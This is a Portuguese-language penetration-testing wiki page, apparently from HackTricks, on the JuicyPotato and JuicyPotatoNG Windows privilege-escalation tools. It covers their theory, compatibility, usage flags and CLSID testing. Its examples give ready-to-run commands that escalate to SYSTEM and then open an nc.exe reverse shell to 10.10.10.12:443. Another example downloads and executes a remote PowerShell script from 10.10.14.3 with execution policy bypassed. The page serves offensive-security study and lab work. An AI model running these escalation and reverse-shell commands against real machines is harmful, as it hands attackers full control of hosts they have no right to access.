# JuicyPotato

{{#include ../../banners/hacktricks-training.md}}

> [!WARNING] > JuicyPotato é legado. Em geral, funciona em versões do Windows até Windows 10 1803 / Windows Server 2016. Alterações da Microsoft introduzidas a partir do Windows 10 1809 / Server 2019 interromperam a técnica original. Para essas versões e as mais recentes, considere alternativas modernas, como PrintSpoofer, RoguePotato, SharpEfsPotato/EfsPotato, GodPotato e outras. Consulte a página abaixo para ver opções e instruções de uso atualizadas.

{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}

## Juicy Potato (explorando os privilégios de ouro) <a href="#juicy-potato-abusing-the-golden-privileges" id="juicy-potato-abusing-the-golden-privileges"></a>

_Uma versão adoçada do_ [_RottenPotatoNG_](https://github.com/breenmachine/RottenPotatoNG)_, com um pouco de suco, ou seja, **outra ferramenta de escalonamento de privilégios locais, de contas de serviço do Windows para NT AUTHORITY\SYSTEM**_<sup>[[1]](#references)</sup>

#### <span class="translation-source-anchor" id="you-can-download-juicypotato-from-httpsciappveyorcomprojectohpejuicy-potatobuildartifacts"></span>Você pode baixar o juicypotato em [https://ci.appveyor.com/project/ohpe/juicy-potato/build/artifacts](https://ci.appveyor.com/project/ohpe/juicy-potato/build/artifacts)

### <span class="translation-source-anchor" id="compatibility-quick-notes"></span>Notas rápidas sobre compatibilidade

- Funciona de forma confiável até Windows 10 1803 e Windows Server 2016 quando o contexto atual tem SeImpersonatePrivilege ou SeAssignPrimaryTokenPrivilege.
- Foi bloqueado pelas medidas de segurança reforçadas da Microsoft no Windows 10 1809 / Windows Server 2019 e versões posteriores. Para essas versões, prefira as alternativas indicadas acima.

### Resumo <a href="#summary" id="summary"></a>

[**Do Readme do Juicy Potato**](https://github.com/ohpe/juicy-potato/blob/master/README.md)**:**<sup>[[1]](#references)</sup>

[RottenPotatoNG](https://github.com/breenmachine/RottenPotatoNG) e suas [variantes](https://github.com/decoder-it/lonelypotato) utilizam a cadeia de escalonamento de privilégios baseada no [`BITS`](<https://msdn.microsoft.com/en-us/library/windows/desktop/bb968799(v=vs.85).aspx>) [serviço](https://github.com/breenmachine/RottenPotatoNG/blob/4eefb0dd89decb9763f2bf52c7a067440a9ec1f0/RottenPotatoEXE/MSFRottenPotato/MSFRottenPotato.cpp#L126) com o listener MiTM em `127.0.0.1:6666` e quando você tem os privilégios `SeImpersonate` ou `SeAssignPrimaryToken`. Durante uma análise de uma versão do Windows, encontramos uma configuração na qual o `BITS` havia sido desativado intencionalmente e a porta `6666` estava ocupada.

Decidimos transformar [RottenPotatoNG](https://github.com/breenmachine/RottenPotatoNG) em uma arma: **Digam olá ao Juicy Potato**.

> Para conhecer a teoria, consulte [Rotten Potato - Escalonamento de privilégios de contas de serviço para SYSTEM](https://foxglovesecurity.com/2016/09/26/rotten-potato-privilege-escalation-from-service-accounts-to-system/) e siga a cadeia de links e referências.<sup>[[4]](#references)</sup>

Além do `BITS`, vários servidores COM podem ser explorados. Eles só precisam:

1. poder ser instanciados pelo usuário atual, normalmente um “usuário de serviço” com privilégios de representação
2. implementar a interface `IMarshal`
3. ser executados como um usuário com privilégios elevados (SYSTEM, Administrador, …)

Após alguns testes, obtivemos e testamos uma extensa lista de [CLSID interessantes](http://ohpe.it/juicy-potato/CLSID/) em várias versões do Windows.

### Detalhes suculentos <a href="#juicy-details" id="juicy-details"></a>

JuicyPotato permite:<sup>[[1]](#references)</sup>

- **CLSID de destino** _escolha qualquer CLSID que quiser._ [_Aqui_](http://ohpe.it/juicy-potato/CLSID/) _você encontra a lista organizada por sistema operacional._
- **Porta de escuta COM** _defina a porta de escuta COM que preferir (em vez da porta 6666 fixa e codificada no marshaling)_
- **Endereço IP de escuta COM** _vincule o servidor a qualquer IP_
- **Modo de criação de processo** _dependendo dos privilégios do usuário personificado, você pode escolher entre:_
  - `CreateProcessWithToken` (requer `SeImpersonate`)
  - `CreateProcessAsUser` (requer `SeAssignPrimaryToken`)
  - `both`
- **Processo a iniciar** _inicie um executável ou script se a exploração for bem-sucedida_
- **Argumento do processo** _personalize os argumentos do processo iniciado_
- **Endereço do servidor RPC** _para uma abordagem discreta, você pode se autenticar em um servidor RPC externo_
- **Porta do servidor RPC** _útil se você quiser se autenticar em um servidor externo e o firewall estiver bloqueando a porta `135`…_
- **Modo de TESTE** _principalmente para fins de teste, por exemplo, testar CLSIDs. Ele cria o DCOM e exibe o usuário do token. Veja_ [_aqui como testar_](http://ohpe.it/juicy-potato/Test/)

### Uso <a href="#usage" id="usage"></a>

```
T:\>JuicyPotato.exe
JuicyPotato v0.1

Mandatory args:
-t createprocess call: <t> CreateProcessWithTokenW, <u> CreateProcessAsUser, <*> try both
-p <program>: program to launch
-l <port>: COM server listen port


Optional args:
-m <ip>: COM server listen address (default 127.0.0.1)
-a <argument>: command line argument to pass to program (default NULL)
-k <ip>: RPC server ip address (default 127.0.0.1)
-n <port>: RPC server listen port (default 135)
```

### Considerações finais <a href="#final-thoughts" id="final-thoughts"></a>

[**Do arquivo Readme do juicy-potato**](https://github.com/ohpe/juicy-potato/blob/master/README.md#final-thoughts)**:**<sup>[[1]](#references)</sup>

Se o usuário tiver os privilégios `SeImpersonate` ou `SeAssignPrimaryToken`, então você é **SYSTEM**.

É quase impossível impedir o abuso de todos esses servidores COM. Você poderia pensar em modificar as permissões desses objetos via `DCOMCNFG`, mas boa sorte — vai ser um desafio.

A solução de fato é proteger contas e aplicativos confidenciais que são executados sob as contas `* SERVICE`. Desativar o `DCOM` certamente impediria essa exploração, mas poderia ter um impacto sério no sistema operacional subjacente.

De: [http://ohpe.it/juicy-potato/](http://ohpe.it/juicy-potato/)<sup>[[3]](#references)</sup>

## JuicyPotatoNG (2022+)

JuicyPotatoNG reintroduz uma elevação local de privilégios no estilo JuicyPotato em versões modernas do Windows, combinando:<sup>[[2]](#references)</sup>
- Resolução DCOM OXID para um servidor RPC local em uma porta escolhida, evitando o antigo listener fixo em 127.0.0.1:6666.
- Um hook SSPI para capturar e personificar a autenticação SYSTEM de entrada sem exigir RpcImpersonateClient, o que também permite CreateProcessAsUser quando apenas o SeAssignPrimaryTokenPrivilege está presente.
- Truques para satisfazer as restrições de ativação do DCOM (por exemplo, o antigo requisito do grupo INTERACTIVE ao direcionar classes do PrintNotify / ActiveX Installer Service).

Observações importantes (comportamento que evolui entre compilações):<sup>[[2]](#references)</sup>
- Setembro de 2022: A técnica inicial funcionava nos destinos compatíveis com Windows 10/11 e Server, usando o “truque do INTERACTIVE”.
- Atualização de janeiro de 2023 dos autores: mais tarde, a Microsoft bloqueou o truque do INTERACTIVE. Um CLSID diferente ({A9819296-E5B3-4E67-8226-5E72CE9E1FB7}) restaura a exploração, mas apenas no Windows 11 / Server 2022, segundo a publicação deles.

Uso básico (mais sinalizadores na ajuda):

```
JuicyPotatoNG.exe -t * -p "C:\Windows\System32\cmd.exe" -a "/c whoami"  
# Useful helpers:  
#  -b  Bruteforce all CLSIDs (testing only; spawns many processes)  
#  -s  Scan for a COM port not filtered by Windows Defender Firewall  
#  -i  Interactive console (only with CreateProcessAsUser)
```

Se o alvo for Windows 10 1809 / Server 2019, onde o JuicyPotato clássico já foi corrigido, prefira as alternativas vinculadas no topo (RoguePotato, PrintSpoofer, EfsPotato/GodPotato etc.). O NG pode ser útil em situações específicas, dependendo da compilação e do estado do serviço.

## <span class="translation-source-anchor" id="examples"></span>Exemplos

Observação: acesse [esta página](https://ohpe.it/juicy-potato/CLSID/) para ver uma lista de CLSIDs que você pode testar.

### <span class="translation-source-anchor" id="get-a-ncexe-reverse-shell"></span>Obter um shell reverso com nc.exe

```
c:\Users\Public>JuicyPotato -l 1337 -c "{4991d34b-80a1-4291-83b6-3328366b9097}" -p c:\windows\system32\cmd.exe -a "/c c:\users\public\desktop\nc.exe -e cmd.exe 10.10.10.12 443" -t *

Testing {4991d34b-80a1-4291-83b6-3328366b9097} 1337
......
[+] authresult 0
{4991d34b-80a1-4291-83b6-3328366b9097};NT AUTHORITY\SYSTEM

[+] CreateProcessWithTokenW OK

c:\Users\Public>
```

### <span class="translation-source-anchor" id="powershell-rev"></span>Shell reverso do PowerShell

```
.\jp.exe -l 1337 -c "{4991d34b-80a1-4291-83b6-3328366b9097}" -p c:\windows\system32\cmd.exe -a "/c powershell -ep bypass iex (New-Object Net.WebClient).DownloadString('http://10.10.14.3:8080/ipst.ps1')" -t *
```

### <span class="translation-source-anchor" id="launch-a-new-cmd-if-you-have-rdp-access"></span>Iniciar um novo CMD (se você tiver acesso por RDP)

![Shell reverso do PowerShell - Iniciar um novo CMD (se você tiver acesso por RDP): Iniciar um novo CMD (se você tiver acesso por RDP)](<../../images/image (300).png>)

## <span class="translation-source-anchor" id="clsid-problems"></span>Problemas com CLSID

Muitas vezes, o CLSID padrão usado pelo JuicyPotato **não funciona** e a exploração falha. Geralmente, são necessárias várias tentativas para encontrar um **CLSID funcional**. Para obter uma lista de CLSIDs a testar em um sistema operacional específico, acesse esta página:

- [https://ohpe.it/juicy-potato/CLSID/](https://ohpe.it/juicy-potato/CLSID/)

### <span class="translation-source-anchor" id="checking-clsids"></span>**Verificar CLSIDs**

Primeiro, você precisará de alguns executáveis além do juicypotato.exe.

Baixe [Join-Object.ps1](https://github.com/ohpe/juicy-potato/blob/master/CLSID/utils/Join-Object.ps1) e carregue-o na sessão do PS; em seguida, baixe e execute [GetCLSID.ps1](https://github.com/ohpe/juicy-potato/blob/master/CLSID/GetCLSID.ps1). Esse script criará uma lista de CLSIDs possíveis para testar.

Em seguida, baixe [test_clsid.bat ](https://github.com/ohpe/juicy-potato/blob/master/Test/test_clsid.bat)(altere o caminho para a lista de CLSIDs e para o executável do juicypotato) e execute-o. Ele começará a testar cada CLSID e, **quando o número da porta mudar, isso indicará que o CLSID funcionou**.

**Verifique** os CLSIDs funcionais **usando o parâmetro -c**

## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [README do Juicy Potato (ohpe/juicy-potato)](https://github.com/ohpe/juicy-potato/blob/master/README.md)
- [2] [Dando uma segunda chance ao JuicyPotato: JuicyPotatoNG (decoder.it)](https://decoder.cloud/2022/09/21/giving-juicypotato-a-second-chance-juicypotatong/)
- [3] [Página do projeto Juicy Potato (ohpe.it)](http://ohpe.it/juicy-potato/)
- [4] [Rotten Potato - Escalonamento de privilégios de contas de serviço para SYSTEM](https://foxglovesecurity.com/2016/09/26/rotten-potato-privilege-escalation-from-service-accounts-to-system/)

{{#include ../../banners/hacktricks-training.md}}
